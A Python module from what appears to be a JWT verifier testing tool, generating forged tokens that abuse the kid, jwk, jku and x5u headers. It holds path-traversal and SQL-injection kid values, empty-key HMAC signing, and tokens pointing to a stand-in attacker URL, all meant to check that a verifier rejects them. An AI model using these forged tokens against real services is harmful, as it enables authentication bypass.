"""Attack: injection in the headers that pick the key (kid, jwk, jku, x5u).

These headers tell the verifier WHICH key to use. If it trusts them without
restriction, an attacker makes it use a key they control:

  - kid: points to a predictable file (e.g. /dev/null -> empty key) or injects
    SQL so the key lookup returns what the attacker wants.
  - jwk: embeds the attacker's own public key inside the token itself.
  - jku / x5u: points to an attacker URL holding their key.

clpip builds a token signed with an ATTACKER key (ephemeral, generated on the
fly) or with an empty key, depending on the case, to check that your verifier
ignores these headers and rejects it. It needs no user input.
"""

from __future__ import annotations

from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.hazmat.primitives import serialization

from ..token import b64url_encode, encode_segment, hmac_sign
from ..signing import from_private_key
from .base import Case, Context, register

_ATTACKER_URL = "https://attacker.example/jwks.json"

_KID_PAYLOADS = {
    "path_traversal": "../../../../../../dev/null",
    "sql_union": "nonexistent' UNION SELECT 'x",
    "absolute_path": "/dev/null",
}


def _attacker_keypair():
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    priv_pem = key.private_bytes(
        serialization.Encoding.PEM,
        serialization.PrivateFormat.PKCS8,
        serialization.NoEncryption(),
    )
    numbers = key.public_key().public_numbers()
    n = numbers.n.to_bytes((numbers.n.bit_length() + 7) // 8, "big")
    e = numbers.e.to_bytes((numbers.e.bit_length() + 7) // 8, "big")
    jwk = {"kty": "RSA", "n": b64url_encode(n), "e": b64url_encode(e)}
    return priv_pem, jwk


@register("header_inject")
def generate(ctx: Context) -> list[Case]:
    cases: list[Case] = []

    # --- kid: paths and SQL. Models /dev/null by signing with an empty key. ---
    for label, value in _KID_PAYLOADS.items():
        header = {"alg": "HS256", "typ": "JWT", "kid": value}
        token = hmac_sign(header, ctx.sample.payload, b"", "HS256")
        cases.append(Case(
            category="header_inject",
            name=f"header_inject/kid_{label}",
            token=token,
            description=f"malicious kid ({label}) with an empty key",
        ))

    # --- jwk / jku / x5u: all signed with an ephemeral attacker key. ---
    priv_pem, jwk = _attacker_keypair()
    sign = from_private_key(priv_pem, "RS256")

    cases.append(Case(
        category="header_inject",
        name="header_inject/embedded_jwk",
        token=sign({"typ": "JWT", "jwk": jwk}, ctx.sample.payload),
        description="attacker public key embedded in the jwk header",
    ))
    cases.append(Case(
        category="header_inject",
        name="header_inject/jku_url",
        token=sign({"typ": "JWT", "kid": "attacker", "jku": _ATTACKER_URL}, ctx.sample.payload),
        description="jku pointing to an attacker JWKS",
    ))
    cases.append(Case(
        category="header_inject",
        name="header_inject/x5u_url",
        token=sign({"typ": "JWT", "kid": "attacker", "x5u": _ATTACKER_URL}, ctx.sample.payload),
        description="x5u pointing to an attacker certificate",
    ))

    return cases
